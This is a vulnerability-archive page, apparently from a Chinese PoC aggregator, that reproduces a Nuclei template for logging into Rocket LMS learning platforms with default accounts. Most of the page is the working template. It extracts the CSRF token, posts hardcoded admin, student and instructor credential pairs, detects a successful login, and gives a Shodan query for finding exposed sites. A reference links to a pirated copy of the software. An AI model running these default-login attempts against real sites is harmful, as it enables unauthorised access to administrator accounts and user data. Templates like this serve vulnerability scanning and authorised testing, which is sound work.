---
title: 'rocketlms-default-login: Rocket LMS - Default Login'
cve: ''
severity: 高危
type: ''
vendor: rocketsoft
product: Rocket LMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rocketlms/rocketlms-default-login.yaml
biupoc_url: https://poc.biu.life/ti/fahJVpn7M9Fla75qIorCMZ0JLgkupomlsD5NCPPZDKKKREJrs8CC2sVyzCTPHI4-AMBTiDoYopW8kxvXtHX2dxI
references:
- https://github.com/Yucaerin/RocketLms
- https://pentest-tools.com/vulnerabilities-exploits/rocket-lms-default-login_27288
- https://cve.imfht.com/poc_detail/9dfaaf2308ba01be5403a1779a47e9b3cd5027fa
- https://s4e.io/tools/rocket-lms-default-login-detection-scanner
- https://codecanyon.net/item/rocket-lms-learning-management-academy-script/33120735
- https://rocketlms.framer.website/
- https://www.youtube.com/watch?v=_jUnzZI0Opo
- https://www.youtube.com/watch?v=rslKZkJpKaA
- https://nullphpscript.com/post/rocket-lms-learning-management-system-nulled/
---

# rocketlms-default-login: Rocket LMS - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fahJVpn7M9Fla75qIorCMZ0JLgkupomlsD5NCPPZDKKKREJrs8CC2sVyzCTPHI4-AMBTiDoYopW8kxvXtHX2dxI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Rocket LMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Rocket LMS default credentials were discovered.

## PoC

```yaml
id: rocketlms-default-login

info:
  name: Rocket LMS - Default Login
  author: hamad501
  severity: high
  description: |
    Rocket LMS default credentials were discovered.
  reference:
    - https://codecanyon.net/item/rocket-lms-learning-management-academy-script/33120735
    - https://github.com/Yucaerin/RocketLms
    - https://medium.com/@naxtarrr/rocket-lms-shell-upload-vulnerability-c400665702f3
  metadata:
    verified: true
    max-request: 4
    vendor: rocketsoft
    product: rocket-lms
    shodan-query: html:"Rocket LMS"
  tags: default-login,lms,rocketlms,vuln

http:
  - raw:
      - |
        GET /login HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Referer: {{RootURL}}/login

      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Referer: {{RootURL}}/login
        Content-Type: application/x-www-form-urlencoded

        _token={{token}}&type=email&email={{username}}&country_code=&mobile=&password={{password}}

    attack: pitchfork
    payloads:
      username:
        - admin@demo.com
        - student@demo.com
        - instructor@demo.com
      password:
        - admin
        - student
        - instructor

    max-redirects: 2
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "/panel"

      - type: status
        status:
          - 302

    extractors:
      - type: regex
        part: body
        name: token
        internal: true
        group: 1
        regex:
          - 'name="_token"\s+value="([^"]+)"'
# digest: 4b0a00483046022100b94234223068a258981837de7d09e19d316f7bf5461c0723031d5377272d114a0221008e8a7e4f95d6ea61019183a9a0346aba2df2677757238afbdb96efd07e5b4bea:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_rocketlms-default-login-rocket-lms-default-login.yaml`](../../pocs/2025/2025_rocketlms-default-login-rocket-lms-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rocketlms/rocketlms-default-login.yaml
- https://github.com/Yucaerin/RocketLms
- https://pentest-tools.com/vulnerabilities-exploits/rocket-lms-default-login_27288
- https://cve.imfht.com/poc_detail/9dfaaf2308ba01be5403a1779a47e9b3cd5027fa
- https://s4e.io/tools/rocket-lms-default-login-detection-scanner
- https://codecanyon.net/item/rocket-lms-learning-management-academy-script/33120735
- https://rocketlms.framer.website/
- https://www.youtube.com/watch?v=_jUnzZI0Opo
- https://www.youtube.com/watch?v=rslKZkJpKaA
- https://nullphpscript.com/post/rocket-lms-learning-management-system-nulled/
